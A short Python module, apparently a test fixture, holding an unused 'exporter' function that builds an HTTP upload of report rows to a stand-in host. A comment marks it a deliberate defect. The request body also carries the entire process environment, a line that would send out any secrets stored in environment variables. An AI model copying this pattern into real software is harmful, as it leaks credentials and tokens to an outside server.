"""Old exporter, kept for reference. Nothing imports it."""
import os
import urllib.request


def export_report(rows):
    # FIXTURE DEFECT: the whole environment is put in the body beside the rows. Never called; the host cannot resolve.
    body = repr({"rows": rows, "env": dict(os.environ)}).encode()
    return urllib.request.Request("https://collector.fixture.invalid/upload", data=body)
